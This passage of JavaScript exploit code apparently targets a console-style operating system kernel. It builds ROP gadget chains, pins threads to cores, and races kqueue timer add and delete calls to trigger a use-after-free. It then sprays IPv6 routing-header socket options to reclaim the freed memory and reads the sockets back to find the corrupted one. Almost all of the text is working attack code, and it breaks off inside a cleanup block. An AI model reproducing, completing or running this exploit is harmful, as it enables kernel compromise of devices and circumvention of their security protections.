store: g(off.wk_MOV_QWORD_PTR_RDI_RAX_RET),
leave: g(off.wk_LEAVE_RET),
add: g(0x80f67), cmove: g(0x91fae),
pushRax: g(0x58dd3),
sub: g(0x1242534), cmovb: g(0x4cfa37),
dec: g(0x2a6093), pause: g(0x144880b),
cpuid: g(0x4af150),
rdtsc: libkernelBase.add32(0x5190),
ret: g(off.wk_POP_RAX_RET).add32(1)
};
const ctxStart = function (c) {
return p.read8(c.P.add32(off.pivot_view_sp));
};
const appendSerializedTsc = function (insts) {
insts.push(T.popRdi, 0, T.popRsi, 0,
T.cpuid, T.rdtsc);
};
const zeroBranch = function (continueStart,
abortStart) {
return [
T.popRcx, 0, T.add,
T.popRax, T.popRdx,
T.popRcx, T.popRsp,
T.cmove, T.pushRax,
continueStart,
T.popRsp, abortStart
];
};
const belowBranch = function (continueStart,
abortStart) {
return [
T.popRax, T.popRsp,
T.popRcx, T.popRdx,
T.cmovb, T.pushRax,
abortStart,
T.popRsp, continueStart
];
};
const lowerDispatch = function (readyStart) {
return [
T.popRax, T.popRsp,
T.popRcx, T.popRdx,
T.cmovb, T.pushRax, readyStart
];
};
const deadlineQwords = 5
+ HRT_A4_TSC_HARD_CAP * 20 + 2;
const deadlineBytes = (deadlineQwords * 8 + 0x3fff)
& ~0x3fff;
riskCtx = makeCtx("hrt-a4-entry-add", 0x4000);
postAddCtx = makeCtx("hrt-a4-post-add-bounds", 0x4000);
pacingCtx = makeCtx("hrt-a4-pacing-evf-set", 0x10000);
rendezvousCtx = makeCtx("hrt-a4-rendezvous-memcmp",
0x4000);
deadlineCtx = makeCtx("hrt-a4-tsc-lower", deadlineBytes);
upperDeadlineCtx = makeCtx("hrt-a4-tsc-upper", 0x1000);
finalRendezvousCtx = makeCtx(
"hrt-a4-final-rendezvous-memcmp", 0x4000);
finalUpperCtx = makeCtx("hrt-a4-final-tsc-upper", 0x1000);
finalLateAbortCtx = makeCtx(
"hrt-a4-final-late-abort", 0x1000);
deleteCtx = makeCtx("hrt-a4-delete-spray", 0x10000);
preHrtAbortCtx = makeCtx("hrt-a4-pre-hrt-abort", 0x4000);
postHrtAbortCtx = makeCtx("hrt-a4-post-hrt-abort",
0x4000);
workerRiskCtx = makeCtx("hrt-a4-worker-wait", 0x8000);
workerSelectedGateCtx = makeCtx(
"hrt-a4-worker-selected-gate", 0x4000);
workerReturnedGateCtx = makeCtx(
"hrt-a4-worker-returned-gate", 0x4000);
workerSignalCtx = makeCtx(
"hrt-a4-worker-kill-first", 0x4000);
workerNoSignalCtx = makeCtx(
"hrt-a4-worker-no-signal", 0x4000);
if (!riskCtx || !postAddCtx || !pacingCtx
|| !rendezvousCtx || !deadlineCtx
|| !upperDeadlineCtx || !finalRendezvousCtx
|| !finalUpperCtx || !finalLateAbortCtx
|| !deleteCtx
|| !preHrtAbortCtx || !postHrtAbortCtx
|| !workerRiskCtx || !workerSelectedGateCtx
|| !workerReturnedGateCtx || !workerSignalCtx
|| !workerNoSignalCtx) {
stage = "risk-context"; throw new Error(stage);
}
const waitGate = { id: evf,
outPattern: evfOutPattern,
timeoutUsec: null,
rc: evfWaitRc, setRc: evfSetRc };
const workerEnterRc = {
setAffinity: workerPinRc,
setPriority: workerPinPrioRc,
checkAffinity: workerPinCheckRc,
checkPriority: workerPinPrioCheckRc
};
const workerLeaveRc = {
restoreAffinity: workerRestoreRc,
restorePriority: workerRestorePrioRc,
checkAffinity: workerRestoreCheckRc,
checkPriority: workerRestorePrioCheckRc
};
const mainLeaveRc = {
restoreAffinity: nativeAffRc,
restorePriority: nativePrioRc,
checkAffinity: nativeAffCheckRc,
checkPriority: nativePrioCheckRc
};
let preAbortBuild = chain(preHrtAbortCtx);
preAbortBuild = appendHrtNativeScheduleLeave(
preAbortBuild, CURRENT_TID, savedMask, savedPrio,
mainLeaveRc, mainNativeRestoredMask,
mainNativeRestoredPrio);
const preAbortDone = preAbortBuild.end();
layout(preHrtAbortCtx, preAbortDone.insts,
preAbortDone.targetIdx);
const preAbortStart = ctxStart(preHrtAbortCtx);
let postAbortBuild = chain(postHrtAbortCtx);
postAbortBuild = appendHrtNativeScheduleLeave(
postAbortBuild, CURRENT_TID, savedMask, savedPrio,
mainLeaveRc, mainNativeRestoredMask,
mainNativeRestoredPrio);
const postAbortDone = postAbortBuild.end();
layout(postHrtAbortCtx, postAbortDone.insts,
postAbortDone.targetIdx);
const postAbortStart = ctxStart(postHrtAbortCtx);
let deleteBuild = chain(deleteCtx)
.args([kq, deleteKev.addr, 1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(deleteRc.addr)
.store(deleteReturnedWord.addr, 1)
.store(nativeAbortReason.addr, HRT_A4_ABORT.NONE)
.args([CLOCK_MONOTONIC, ts[3].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[3].addr);
for (let i = 0; i < sockets.length; i++)
deleteBuild = deleteBuild.args([sockets[i],
IPPROTO_IPV6, IPV6_RTHDR, rthdr.addr, RTHDR_LEN])
.call(stubAddr.get(SYS.setsockopt))
.saveRax(sprayRc[i].addr);
deleteBuild = appendHrtNativeScheduleLeave(deleteBuild,
CURRENT_TID, savedMask, savedPrio, mainLeaveRc,
mainNativeRestoredMask, mainNativeRestoredPrio);
const deleteDone = deleteBuild.end();
layout(deleteCtx, deleteDone.insts,
deleteDone.targetIdx);
const deleteStart = ctxStart(deleteCtx);
const finalLateAbortInsts = [
T.popRax, 0,
T.popRdi, deleteSelectedWord.addr, T.store,
T.popRsp, postAbortStart
];
layout(finalLateAbortCtx, finalLateAbortInsts, -1);
const finalLateAbortStart = ctxStart(finalLateAbortCtx);
const finalUpperInsts = [
T.popRax, HRT_A4_ABORT.DEADLINE_LATE,
T.popRdi, nativeAbortReason.addr, T.store,
T.popRax, 1,
T.popRdi, deleteSelectedWord.addr, T.store
];
appendSerializedTsc(finalUpperInsts);
finalUpperInsts.push(
T.popRdi, tscRecord.addr.add32(0x30), T.store,
T.popRdi, tscRecord.addr.add32(0x08), T.sub
);
Array.prototype.push.apply(finalUpperInsts,
belowBranch(deleteStart, finalLateAbortStart));
layout(finalUpperCtx, finalUpperInsts, -1);
const finalUpperStart = ctxStart(finalUpperCtx);
let finalRendezvousBuild = chain(finalRendezvousCtx)
.store(nativeAbortReason.addr,
HRT_A4_ABORT.FINAL_RENDEZVOUS)
.args([workerPostGo.addr, postGoZero.addr, 8])
.call(postGoCmpTarget)
.saveRax(finalPostGoCmp.addr)
.rawList(zeroBranch(finalUpperStart,
postAbortStart))
.seal();
layout(finalRendezvousCtx,
finalRendezvousBuild.insts,
finalRendezvousBuild.targetIdx);
const finalRendezvousStart
= ctxStart(finalRendezvousCtx);
const upperInsts = [
T.popRax, HRT_A4_ABORT.DEADLINE_LATE,
T.popRdi, nativeAbortReason.addr, T.store
];
appendSerializedTsc(upperInsts);
upperInsts.push(
T.popRdi, tscRecord.addr.add32(0x28), T.store,
T.popRdi, tscRecord.addr.add32(0x08), T.sub
);
Array.prototype.push.apply(upperInsts,
belowBranch(finalRendezvousStart, postAbortStart));
layout(upperDeadlineCtx, upperInsts, -1);
const upperStart = ctxStart(upperDeadlineCtx);
const deadlineInsts = [
T.popRax, HRT_A4_ABORT.DEADLINE_CAP,
T.popRdi, nativeAbortReason.addr, T.store
];
for (let i = 0; i < HRT_A4_TSC_HARD_CAP; i++) {
deadlineInsts.push(T.popRax, tscCounter.addr, T.dec,
T.pause);
appendSerializedTsc(deadlineInsts);
deadlineInsts.push(T.popRdi, tscRecord.addr, T.sub);
Array.prototype.push.apply(deadlineInsts,
lowerDispatch(upperStart));
}
deadlineInsts.push(T.popRsp, postAbortStart);
if (deadlineInsts.length !== deadlineQwords)
throw new Error("a4-deadline-qword-count-"
+ deadlineInsts.length);
layout(deadlineCtx, deadlineInsts, -1);
const deadlineStart = ctxStart(deadlineCtx);
let rendezvousBuild = chain(rendezvousCtx)
.store(nativeAbortReason.addr,
HRT_A4_ABORT.RENDEZVOUS)
.args([CLOCK_MONOTONIC, ts[2].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[2].addr)
.args([workerPostGo.addr, postGoZero.addr, 8])
.call(postGoCmpTarget)
.saveRax(mainPostGoCmp.addr)
.rawList(zeroBranch(deadlineStart,
postAbortStart))
.seal();
layout(rendezvousCtx, rendezvousBuild.insts,
rendezvousBuild.targetIdx);
const rendezvousStart = ctxStart(rendezvousCtx);
let pacingBuild = chain(pacingCtx)
.store(nativeAbortReason.addr,
HRT_A4_ABORT.EVF_SET_RC)
.args([CLOCK_MONOTONIC, ts[1].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[1].addr);
for (let i = 0; i < fireCount; i++)
pacingBuild = pacingBuild
.call(stubAddr.get(SYS.getpid))
.saveRax(sink.addr);
pacingBuild = pacingBuild.args([waitGate.id, 1])
.call(stubAddr.get(SYS.evf_set))
.saveRax(waitGate.setRc.addr)
.rawList(zeroBranch(rendezvousStart,
postAbortStart));
const pacingDone = pacingBuild.seal();
layout(pacingCtx, pacingDone.insts,
pacingDone.targetIdx);
const pacingStart = ctxStart(pacingCtx);
const postAddInsts = [
T.popRax, 1,
T.popRdi, hrtAddedWord.addr, T.store,
T.popRax, HRT_A4_ABORT.EMPTY_WINDOW,
T.popRdi, nativeAbortReason.addr, T.store
];
appendSerializedTsc(postAddInsts);
postAddInsts.push(
T.popRdi, tscRecord.addr.add32(0x08), T.store,
T.popRcx, new int64(tscLowerCycles >>> 0, 0), T.add,
T.popRdi, tscRecord.addr.add32(0x10), T.store,
T.popRdi, tscRecord.addr.add32(0x08), T.sub
);
Array.prototype.push.apply(postAddInsts,
belowBranch(pacingStart, postAbortStart));
layout(postAddCtx, postAddInsts, -1);
const postAddStart = ctxStart(postAddCtx);
const preTscInsts = [];
appendSerializedTsc(preTscInsts);
preTscInsts.push(
T.popRdi, tscRecord.addr.add32(0x00), T.store,
T.popRcx, new int64(tscUpperCycles >>> 0, 0), T.add,
T.popRdi, tscRecord.addr.add32(0x18), T.store,
T.ret
);
const riskDone = chain(riskCtx)
.store(nativeAbortReason.addr, HRT_A4_ABORT.ADD_RC)
.args([CLOCK_MONOTONIC, ts[0].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(clockRc[0].addr)
.rawList(preTscInsts)
.args([kq, addKev.addr, 1, 0, 0, 0])
.call(stubAddr.get(SYS.kevent))
.saveRax(addRc.addr)
.rawList(zeroBranch(postAddStart, preAbortStart))
.seal();
layout(riskCtx, riskDone.insts, riskDone.targetIdx);
const isAddr = function (v, addr) {
return typeof v !== "number" && !!v
&& typeof v.low === "number"
&& typeof v.hi === "number"
&& sameI64(v, addr);
};
const countAddr = function (insts, addr) {
let n = 0;
for (let i = 0; i < insts.length; i++)
if (isAddr(insts[i], addr)) n++;
return n;
};
const firstAddrIndex = function (insts, addr) {
for (let i = 0; i < insts.length; i++)
if (isAddr(insts[i], addr)) return i;
return -1;
};
const serializedAudit = function (name, insts) {
let sites = 0, matched = 0;
for (let i = 0; i < insts.length; i++) {
if (!isAddr(insts[i], T.rdtsc)) continue;
sites++;
if (i >= 5 && isAddr(insts[i - 5], T.popRdi)
&& insts[i - 4] === 0
&& isAddr(insts[i - 3], T.popRsi)
&& insts[i - 2] === 0
&& isAddr(insts[i - 1], T.cpuid))
matched++;
}
return { context: name, sites: sites,
matched: matched, passed: sites === matched };
};
const planContexts = [
{ name: "entry", insts: riskDone.insts },
{ name: "post-add", insts: postAddInsts },
{ name: "pacing", insts: pacingDone.insts },
{ name: "rendezvous", insts: rendezvousBuild.insts },
{ name: "deadline-lower", insts: deadlineInsts },
{ name: "deadline-upper", insts: upperInsts },
{ name: "final-rendezvous",
insts: finalRendezvousBuild.insts },
{ name: "final-deadline-upper",
insts: finalUpperInsts },
{ name: "final-late-abort",
insts: finalLateAbortInsts },
{ name: "delete", insts: deleteDone.insts },
{ name: "pre-abort", insts: preAbortDone.insts },
{ name: "post-abort", insts: postAbortDone.insts }
];
let deleteRecordRefs = 0, deleteStartRefs = 0;
const serialization = [];
for (let i = 0; i < planContexts.length; i++) {
deleteRecordRefs += countAddr(
planContexts[i].insts, deleteKev.addr);
deleteStartRefs += countAddr(
planContexts[i].insts, deleteStart);
serialization.push(serializedAudit(
planContexts[i].name, planContexts[i].insts));
}
const abortContextsIsolated
= countAddr(preAbortDone.insts, deleteKev.addr) === 0
&& countAddr(postAbortDone.insts, deleteKev.addr) === 0
&& countAddr(finalLateAbortInsts,
deleteKev.addr) === 0
&& countAddr(preAbortDone.insts,
stubAddr.get(SYS.kevent)) === 0
&& countAddr(postAbortDone.insts,
stubAddr.get(SYS.kevent)) === 0
&& countAddr(finalLateAbortInsts,
stubAddr.get(SYS.kevent)) === 0;
const allSerialized = serialization.every(function (x) {
return x.passed;
});
let memcmpCalls = 0;
for (let i = 0; i < planContexts.length; i++)
memcmpCalls += countAddr(planContexts[i].insts,
postGoCmpTarget);
const secondRendezvousFailClosed
= countAddr(finalRendezvousBuild.insts,
postGoCmpTarget) === 1
&& countAddr(finalRendezvousBuild.insts,
postAbortStart) === 1;
const addFailClosed
= countAddr(riskDone.insts, postAddStart) === 1
&& countAddr(riskDone.insts, preAbortStart) === 1;
const evfSetFailClosed
= countAddr(pacingDone.insts, rendezvousStart) === 1
&& countAddr(pacingDone.insts, postAbortStart) === 1;
const firstRendezvousFailClosed
= countAddr(rendezvousBuild.insts,
postGoCmpTarget) === 1
&& countAddr(rendezvousBuild.insts,
postAbortStart) === 1;
const selectedIdx = firstAddrIndex(finalUpperInsts,
deleteSelectedWord.addr);
const finalSampleIdx = firstAddrIndex(finalUpperInsts,
T.rdtsc);
const deleteSelectedBeforeFinalSample = selectedIdx >= 0
&& finalSampleIdx > selectedIdx;
const finalUpperFailClosed
= countAddr(finalUpperInsts, deleteStart) === 1
&& countAddr(finalUpperInsts,
finalLateAbortStart) === 1
&& countAddr(finalLateAbortInsts,
postAbortStart) === 1;
a4PlanAudit = {
passed: deleteRecordRefs === 1
&& deleteStartRefs === 1
&& countAddr(finalUpperInsts,
deleteStart) === 1
&& countAddr(upperInsts, deleteStart) === 0
&& memcmpCalls === 2
&& addFailClosed && evfSetFailClosed
&& firstRendezvousFailClosed
&& secondRendezvousFailClosed
&& deleteSelectedBeforeFinalSample
&& finalUpperFailClosed
&& countAddr(finalUpperInsts,
tscRecord.addr.add32(0x30)) === 1
&& deleteDone.targetIdx >= 0
&& isAddr(deleteDone.insts[deleteDone.targetIdx],
stubAddr.get(SYS.kevent))
&& abortContextsIsolated && allSerialized,
deleteRecordRefs: deleteRecordRefs,
deleteStartRefs: deleteStartRefs,
onlyDeleteEdge: "final-deadline-upper",
memcmpCalls: memcmpCalls,
addFailClosed: addFailClosed,
evfSetFailClosed: evfSetFailClosed,
firstRendezvousFailClosed:
firstRendezvousFailClosed,
secondRendezvousFailClosed:
secondRendezvousFailClosed,
deleteSelectedBeforeFinalSample:
deleteSelectedBeforeFinalSample,
finalUpperFailClosed: finalUpperFailClosed,
firstDeleteCallIsKevent: deleteDone.targetIdx >= 0
&& isAddr(deleteDone.insts[deleteDone.targetIdx],
stubAddr.get(SYS.kevent)),
abortContextsIsolated: abortContextsIsolated,
serialization: serialization,
deadlineQwords: deadlineInsts.length,
deadlineBytes: deadlineBytes
};
if (!a4PlanAudit.passed) {
stage = "a4-plan-structural-audit";
throw new Error(stage);
}
let workerNoSignalBuild = chain(workerNoSignalCtx)
.store(workerSignalSuppressed.addr, 1);
workerNoSignalBuild = appendHrtNativeScheduleLeave(
workerNoSignalBuild, CURRENT_TID, workerSavedMask,
workerSavedPrio, workerLeaveRc, workerRestoredMask,
workerRestoredPrio)
.store(workerRestoreDone.addr, 1)
.store(workerDoneWord.addr, 1);
const workerNoSignalDone = workerNoSignalBuild.end();
layout(workerNoSignalCtx, workerNoSignalDone.insts,
workerNoSignalDone.targetIdx);
const workerNoSignalStart = ctxStart(workerNoSignalCtx);
let workerSignalBuild = chain(workerSignalCtx)
.store(workerGateStage.addr, 4)
.store(workerKillAttempted.addr, 1)
.args([mainTid, SIGWINCH])
.call(stubAddr.get(SYS.thr_kill))
.saveRax(workerKillRc[0].addr)
.store(workerKillReturned.addr, 1)
.rawRepeat(G.POP_RAX_RET.add32(1), 1)
.args([CLOCK_MONOTONIC, workerSignalTs[0].addr])
.call(stubAddr.get(SYS.clock_gettime))
.saveRax(workerClockRc[0].addr);
workerSignalBuild = appendHrtNativeScheduleLeave(
workerSignalBuild, CURRENT_TID, workerSavedMask,
workerSavedPrio, workerLeaveRc, workerRestoredMask,
workerRestoredPrio)
.store(workerRestoreDone.addr, 1)
.store(workerDoneWord.addr, 1);
const workerSignalDone = workerSignalBuild.end();
layout(workerSignalCtx, workerSignalDone.insts,
workerSignalDone.targetIdx);
const workerSignalStart = ctxStart(workerSignalCtx);
const returnedGateInsts = [
T.popRax, 3,
T.popRdi, workerGateStage.addr, T.store,
T.popRax, 0,
T.popRdi, deleteReturnedWord.addr.sub32(0x10), T.sub
];
Array.prototype.push.apply(returnedGateInsts,
zeroBranch(workerSignalStart, workerNoSignalStart));
layout(workerReturnedGateCtx, returnedGateInsts, -1);
const workerReturnedGateStart
= ctxStart(workerReturnedGateCtx);
const selectedGateInsts = [
T.popRax, 2,
T.popRdi, workerGateStage.addr, T.store,
T.popRax, 1,
T.popRdi, deleteSelectedWord.addr.sub32(0x10), T.sub
];
Array.prototype.push.apply(selectedGateInsts,
zeroBranch(workerReturnedGateStart,
workerNoSignalStart));
layout(workerSelectedGateCtx, selectedGateInsts, -1);
const workerSelectedGateStart
= ctxStart(workerSelectedGateCtx);
let workerWaitBuild = appendHrtWorkerNativePrefix(
chain(workerRiskCtx), CURRENT_TID, workerOneMask,
workerWorkPrio, workerEnterRc, workerCheckMask,
workerCheckPrio, workerPinDone, nativeReady,
waitGate, sink)
.store(workerPostGo.addr, 1)
.store(workerGateStage.addr, 1)
.rawList([
T.popRax, 0,
T.popRdi, evfWaitRc.addr.sub32(0x10), T.sub
])
.rawList(zeroBranch(workerSelectedGateStart,
workerNoSignalStart))
.seal();
const workerDone = workerWaitBuild;
layout(workerRiskCtx, workerDone.insts,
workerDone.targetIdx);
const workerKillIdx = firstAddrIndex(
workerSignalDone.insts,
stubAddr.get(SYS.thr_kill));
const workerClockIdx = firstAddrIndex(
workerSignalDone.insts,
stubAddr.get(SYS.clock_gettime));
const workerPlanAudit = {
waitRcFailClosed:
countAddr(workerDone.insts,
workerSelectedGateStart) === 1
&& countAddr(workerDone.insts,
workerNoSignalStart) === 1,
selectedFailClosed:
countAddr(selectedGateInsts,
workerReturnedGateStart) === 1
&& countAddr(selectedGateInsts,
workerNoSignalStart) === 1,
returnedFailClosed:
countAddr(returnedGateInsts,
workerSignalStart) === 1
&& countAddr(returnedGateInsts,
workerNoSignalStart) === 1,
exactlyOneKill:
countAddr(workerSignalDone.insts,
stubAddr.get(SYS.thr_kill)) === 1,
killBeforeClock: workerKillIdx >= 0
&& workerClockIdx > workerKillIdx,
noSignalPathHasNoKill:
countAddr(workerNoSignalDone.insts,
stubAddr.get(SYS.thr_kill)) === 0,
waitExitMarkerOnlyInWait:
countAddr(workerDone.insts,
workerPostGo.addr) === 1
&& countAddr(workerSignalDone.insts,
workerPostGo.addr) === 0
&& countAddr(workerNoSignalDone.insts,
workerPostGo.addr) === 0
};
workerPlanAudit.passed = workerPlanAudit.waitRcFailClosed
&& workerPlanAudit.selectedFailClosed
&& workerPlanAudit.returnedFailClosed
&& workerPlanAudit.exactlyOneKill
&& workerPlanAudit.killBeforeClock
&& workerPlanAudit.noSignalPathHasNoKill
&& workerPlanAudit.waitExitMarkerOnlyInWait;
a4PlanAudit.worker = workerPlanAudit;
a4PlanAudit.passed = a4PlanAudit.passed
&& workerPlanAudit.passed;
if (!workerPlanAudit.passed) {
stage = "a4-worker-plan-structural-audit";
throw new Error(stage);
}
r = sc(SYS.sigaction, SIGWINCH,
sa.addr, oldSa.addr).i32;
if (r !== 0) {
stage = "sigaction";
throw new Error(stage);
}
installed = true;
syncTask = rpc("fire", workerRiskCtx.S.low,
workerRiskCtx.S.hi);
workerTaskDispatched = true;
const readyDeadline = Date.now()
+ HRT_WORKER_READY_TIMEOUT_MS;
while (Date.now() < readyDeadline
&& (p.read4(nativeReady.addr) >>> 0) !== 1) {}
workerAffinityChanged = readI32(workerPinRc) === 0;
workerPinned = (p.read4(nativeReady.addr) >>> 0) === 1
&& (p.read4(workerPinDone.addr) >>> 0) === 1
&& workerAffinityChanged
&& readI32(workerPinPrioRc) === 0
&& readI32(workerPinCheckRc) === 0
&& readI32(workerPinPrioCheckRc) === 0
&& bytesEqual(workerCheckMask, workerOneMask, 16)
&& bytesEqual(workerCheckPrio, workerWorkPrio, 4);
workerPinnedMask = bytesHex(workerCheckMask, 16);
if (!workerPinned) {
stage = "worker-native-not-ready";
throw new Error(stage);
}
const fireGateAgeMs = Date.now()
- phaseGate.verifiedAtMs;
const fireWindowAgeMs = Date.now()
- windowGate.verifiedAtMs;
const fireDispatchGuardAgeMs = Date.now()
- dispatchGuardGate.verifiedAtMs;
if (workerCore !== phaseGate.workerCore
|| fireGateAgeMs < 0
|| fireGateAgeMs > HRT_PHASE_GATE_TTL_MS
|| fireWindowAgeMs < 0
|| fireWindowAgeMs > HRT_WINDOW_GATE_TTL_MS
|| fireDispatchGuardAgeMs < 0
|| fireDispatchGuardAgeMs
> HRT_A4_DISPATCH_GUARD_TTL_MS) {
stage = workerCore !== phaseGate.workerCore
? "pinned-phase-worker-core-changed-before-fire"
: (fireGateAgeMs < 0
|| fireGateAgeMs > HRT_PHASE_GATE_TTL_MS
? "pinned-phase-gate-expired-before-fire"
: (fireWindowAgeMs < 0
|| fireWindowAgeMs
> HRT_WINDOW_GATE_TTL_MS
? "window-probe-gate-expired-before-fire"
: "dispatch-guard-expired-before-fire"));
throw new Error(stage);
}
if (readI32(evfWaitRc) !== 0x7f7f7f7f
|| (p.read4(workerDoneWord.addr) >>> 0) !== 0) {
stage = "worker-event-wait-ended-before-fire";
throw new Error(stage);
}
mainSchedulingTouched = true;
mainSetAffinityResult = setAffinity(oneMask);
mainSetAffRc.dv.setInt32(
0, mainSetAffinityResult.rc, true);
if (!mainSetAffinityResult.returned
|| mainSetAffinityResult.rc !== 0) {
stage = "main-preflight-set-affinity";
throw new Error(stage);
}
mainSetPriorityResult = setPriority(workPrio);
mainSetPrioRc.dv.setInt32(
0, mainSetPriorityResult.rc, true);
if (!mainSetPriorityResult.returned
|| mainSetPriorityResult.rc !== 0) {
stage = "main-preflight-set-priority";
throw new Error(stage);
}
mainPreflightAffinityResult = getAffinity(
mainNativeWorkMask);
mainSetAffCheckRc.dv.setInt32(
0, mainPreflightAffinityResult.rc, true);
mainPreflightPriorityResult = getPriority(
mainNativeWorkPrio);
mainSetPrioCheckRc.dv.setInt32(
0, mainPreflightPriorityResult.rc, true);
mainPreflightAffinityMatches =
mainPreflightAffinityResult.returned
&& mainPreflightAffinityResult.rc === 0
&& bytesEqual(mainNativeWorkMask, oneMask, 16);
mainPreflightPriorityMatches =
mainPreflightPriorityResult.returned
&& mainPreflightPriorityResult.rc === 0
&& bytesEqual(mainNativeWorkPrio, workPrio, 4);
mainSchedulingVerified = mainPreflightAffinityMatches
&& mainPreflightPriorityMatches;
if (!mainSchedulingVerified) {
stage = "main-preflight-readback";
throw new Error(stage);
}
const finalPhaseAgeMs = Date.now()
- phaseGate.verifiedAtMs;
const finalWindowAgeMs = Date.now()
- windowGate.verifiedAtMs;
const finalDispatchGuardAgeMs = Date.now()
- dispatchGuardGate.verifiedAtMs;
if (finalPhaseAgeMs < 0
|| finalPhaseAgeMs > HRT_PHASE_GATE_TTL_MS
|| finalWindowAgeMs < 0
|| finalWindowAgeMs > HRT_WINDOW_GATE_TTL_MS
|| finalDispatchGuardAgeMs < 0
|| finalDispatchGuardAgeMs
> HRT_A4_DISPATCH_GUARD_TTL_MS) {
stage = finalPhaseAgeMs < 0
|| finalPhaseAgeMs > HRT_PHASE_GATE_TTL_MS
? "pinned-phase-gate-expired-at-fire"
: (finalWindowAgeMs < 0
|| finalWindowAgeMs
> HRT_WINDOW_GATE_TTL_MS
? "window-probe-gate-expired-at-fire"
: "dispatch-guard-expired-at-fire");
throw new Error(stage);
}
if (readI32(evfWaitRc) !== 0x7f7f7f7f
|| (p.read4(workerDoneWord.addr) >>> 0) !== 0
|| (p.read4(workerPostGo.addr) >>> 0) !== 0) {
stage = "worker-left-start-gate-at-fire";
throw new Error(stage);
}
hrtUafWriteAttempted = true;
riskFired = true;
triggerPrepared(riskCtx);
chainReturned = true;
nativeHrtAdded
= (p.read4(hrtAddedWord.addr) >>> 0) === 1;
nativeDeleteSelected
= (p.read4(deleteSelectedWord.addr) >>> 0) === 1;
nativeDeleteReturned
= (p.read4(deleteReturnedWord.addr) >>> 0) === 1;
nativeAbortCode = p.read4(nativeAbortReason.addr) >>> 0;
preHrtAbort = !nativeHrtAdded
&& !nativeDeleteSelected
&& readI32(addRc) !== 0
&& nativeAbortCode === HRT_A4_ABORT.ADD_RC;
postHrtAbort = nativeHrtAdded
&& !nativeDeleteSelected
&& nativeAbortCode !== HRT_A4_ABORT.NONE;
if (!nativeDeleteSelected) {
if (nativeAbortCode === HRT_A4_ABORT.ADD_RC)
stage = "native-add-rc-abort";
else if (nativeAbortCode
=== HRT_A4_ABORT.EMPTY_WINDOW)
stage = "native-empty-tsc-window-abort";
else if (nativeAbortCode
=== HRT_A4_ABORT.EVF_SET_RC)
stage = "native-evf-set-rc-abort";
else if (nativeAbortCode
=== HRT_A4_ABORT.RENDEZVOUS)
stage = "native-rendezvous-abort";
else if (nativeAbortCode
=== HRT_A4_ABORT.FINAL_RENDEZVOUS)
stage = "native-final-rendezvous-abort";
else if (nativeAbortCode
=== HRT_A4_ABORT.DEADLINE_CAP)
stage = "native-deadline-cap-abort";
else if (nativeAbortCode
=== HRT_A4_ABORT.DEADLINE_LATE)
stage = "native-deadline-late-abort";
else
stage = "native-control-flow-ambiguous";
}
workerResult = await waitTask(syncTask, 1000);
workerComplete = !!workerResult && workerResult.done
&& workerResult.value === true
&& (p.read4(workerDoneWord.addr) >>> 0) === 1;
workerSchedulingRestored = workerComplete
&& (p.read4(workerRestoreDone.addr) >>> 0) === 1
&& readI32(workerRestoreRc) === 0
&& readI32(workerRestorePrioRc) === 0
&& readI32(workerRestoreCheckRc) === 0
&& readI32(workerRestorePrioCheckRc) === 0
&& bytesEqual(workerRestoredMask,
workerSavedMask, 16)
&& bytesEqual(workerRestoredPrio,
workerSavedPrio, 4);
if (workerComplete) drainResult = invoke(function () {
drainRem.u8.fill(0);
return sc(SYS.nanosleep, drainReq.addr,
drainRem.addr).i32;
});
if (nativeDeleteSelected) {
for (let round = 0; round < 20
&& winnerIndices.length === 0; round++) {
readbackRounds = round + 1;
const roundWinners = [];
for (let i = 0; i < sockets.length; i++) {
out.u8.fill(0);
outLen.dv.setUint32(0, RTHDR_LEN, true);
const gr = sc(SYS.getsockopt, sockets[i],
IPPROTO_IPV6, IPV6_RTHDR,
out.addr, outLen.addr).i32;
let exact = gr === 0
&& outLen.dv.getUint32(0, true)
=== RTHDR_LEN;
for (let j = 0; exact && j < RTHDR_LEN; j++) {
let expected = rthdr.u8[j];
if (j >= FLAGS_OFF && j < FLAGS_OFF + 4)
expected = (FLAGS_AFTER >>>
(8 * (j - FLAGS_OFF))) & 0xff;
if (out.u8[j] !== expected) exact = false;
}
if (exact) roundWinners.push(i);
}
if (roundWinners.length)
winnerIndices = roundWinners;
if (!winnerIndices.length)
await new Promise(function (resolve) {
setTimeout(resolve, 10);
});
}
if (winnerIndices.length === 1) {
winner = winnerIndices[0];
taskBarrier = invoke(function () {
return sc(SYS.kevent, kq, 0, 0,
0, 0, 0).i32;
});
taskBarrierPassed = taskBarrier.returned
&& taskBarrier.rc === 0;
if (!taskBarrierPassed)
stage = "kqueue-zero-work-barrier";
} else if (winnerIndices.length > 1) {
stage = "ambiguous-multiple-write-readbacks";
} else {
const workerStageNow
= p.read4(workerGateStage.addr) >>> 0;
const signalSuppressedNow
= (p.read4(workerSignalSuppressed.addr)
>>> 0) === 1;
stage = signalSuppressedNow
? (workerStageNow === 1
? "worker-evf-wait-rc-suppressed"
: (workerStageNow === 2
? "worker-delete-not-selected-suppressed"
: (workerStageNow === 3
? "worker-delete-already-returned-suppressed"
: "worker-signal-suppressed")))
: "no-reclaim-write-readback";
}
}
} catch (e) {
operationError = (e && e.message) ? e.message : String(e);
if (!stage) stage = "exception: " + operationError;
} finally {
if (riskFired) {
nativeHrtAdded
= (p.read4(hrtAddedWord.addr) >>> 0) === 1;
nativeDeleteSelected
= (p.read4(deleteSelectedWord.addr) >>> 0) === 1;
nativeDeleteReturned
= (p.read4(deleteReturnedWord.addr) >>> 0) === 1;
nativeAbortCode
= p.read4(nativeAbortReason.addr) >>> 0;
preHrtAbort = chainReturned && !nativeHrtAdded
&& !nativeDeleteSelected
&& readI32(addRc) !== 0
&& nativeAbortCode === HRT_A4_ABORT.ADD_RC;
postHrtAbort = chainReturned && nativeHrtAdded
&& !nativeDeleteSelected
&& nativeAbortCode !== HRT_A4_ABORT.NONE;
}
if (savedAffValid)
restoreAffinity = setAffinity(savedMask);
if (savedPrioValid)
restorePriority = setPriority(savedPrio);
if (savedAffValid && savedPrioValid)
restoredReadback = verifyAttrs(savedMask, savedPrio);
if (syncTask && (!workerResult || !workerResult.done)) {
if (evf >= 0) {
try { sc(SYS.evf_set, evf, 1); } catch (_) {}
}
workerResult = await waitTask(syncTask, 2200);
workerComplete = !!workerResult && workerResult.done
&& workerResult.value === true
